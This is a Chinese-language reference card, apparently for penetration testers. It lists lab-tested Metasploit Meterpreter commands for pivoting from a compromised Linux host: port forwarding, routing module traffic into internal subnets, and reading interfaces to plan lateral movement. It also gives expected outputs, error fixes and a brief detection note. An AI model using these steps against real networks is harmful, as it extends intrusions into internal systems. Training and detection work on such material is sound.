# Meterpreter 网络与端口（R-MSF-18）

- 服务：Meterpreter 会话（Linux 目标） ｜ 端口：`<LHOST_PORT>/tcp`（本地转发监听） ｜ 动作：端口转发、添加模块路由并查看目标接口 ｜ 工具：`msfconsole`（`sessions`、`portfwd`、`route`、`ifconfig`） ｜ 适用系统与版本：Linux 目标；Metasploit Framework 6.5.x（核对版本 6.5.7-dev） ｜ 前提：Meterpreter 会话 ｜ 占位符：`<SESSION_ID>`、`<LHOST_PORT>`、`<PORT>`、`<REMOTE_HOST>` ｜ 证据状态：靶场实测

## 端口转发与路由

`sessions -i <SESSION_ID> -C "portfwd add -l <LHOST_PORT> -p <PORT> -r <REMOTE_HOST>"`
条件：需要把目标侧可见的服务绕到攻击方本机做工具测试时使用。
作用：`-l` 本地监听端口，`-p` 远端端口，`-r` 远端主机（按目标视角）；立即在攻击方起本地监听。
`sessions -i <SESSION_ID> -C "portfwd list"`
条件：转发添加后确认规则是否生效时使用。
作用：`portfwd list` 列出索引、本地地址、远端地址与方向。
`sessions -i <SESSION_ID> -C "portfwd flush"`
条件：清理全部转发规则时使用；`portfwd delete` 可按索引单条删除。
作用：`portfwd flush` 停止并清空当前会话的全部端口转发。
`route add <REMOTE_HOST> 255.0.0.0 <SESSION_ID>`
条件：已建立 Meterpreter 会话，需要让后续 Metasploit 模块经该会话访问内网网段时使用。
作用：`route add <网段> <掩码> <会话号>` 把模块流量引入会话；只影响 Metasploit 模块流量。
`route print`
条件：添加路由后核对路由表时使用。
作用：`route print` 列出当前模块路由。
`sessions -i <SESSION_ID> -C "ifconfig"`
条件：需要判断从哪个网段继续横向时使用。
作用：`ifconfig` 输出目标视角的接口、IPv4 地址与掩码。

## 预期输出与失败分支

- 转发成功：`[*] Forward TCP relay created: (local) :<LHOST_PORT> -> (remote) <REMOTE_HOST>:<PORT>`；`portfwd list` 表格列为 `Index Local Remote Direction`，本地地址显示 `0.0.0.0:<LHOST_PORT>`、方向 `Forward`，末尾给出活动转发条数。
- `portfwd flush` 输出 `[*] Successfully stopped TCP relay on 0.0.0.0:<LHOST_PORT>` 与 `[*] Successfully flushed <n> rules`。
- `route add` 输出 `[*] Route added`；`route print` 列出路由表。
- `portfwd` 立刻在攻击方起本地监听；`route add` 只影响 Metasploit 模块流量，不会给本机 shell 自动提供代理，本机命令行工具走内网需 `socks_proxy` + `proxychains`（文档核对）。
- `Rex::BindFailed The address is already in use or unavailable`：把 `addr:port` 塞进 `-l`、用 `-L` 另指绑定地址，或本地端口被占时出现；正确写法是 `-l <LHOST_PORT> -p <PORT> -r <REMOTE_HOST>`（`-l` 只接端口号）。
- 路由添加成功但访问不了：被路由网段在目标侧不可达（需经多跳），换 `socks_proxy`/端口转发再试。

## 对应检测观测

- 目标侧出现的转发连接与端口监听；攻击方出现的本地代理端口。

## 来源与许可

- Metasploit Framework 6.5.x 靶场实测（核对版本 6.5.7-dev）；许可 BSD。
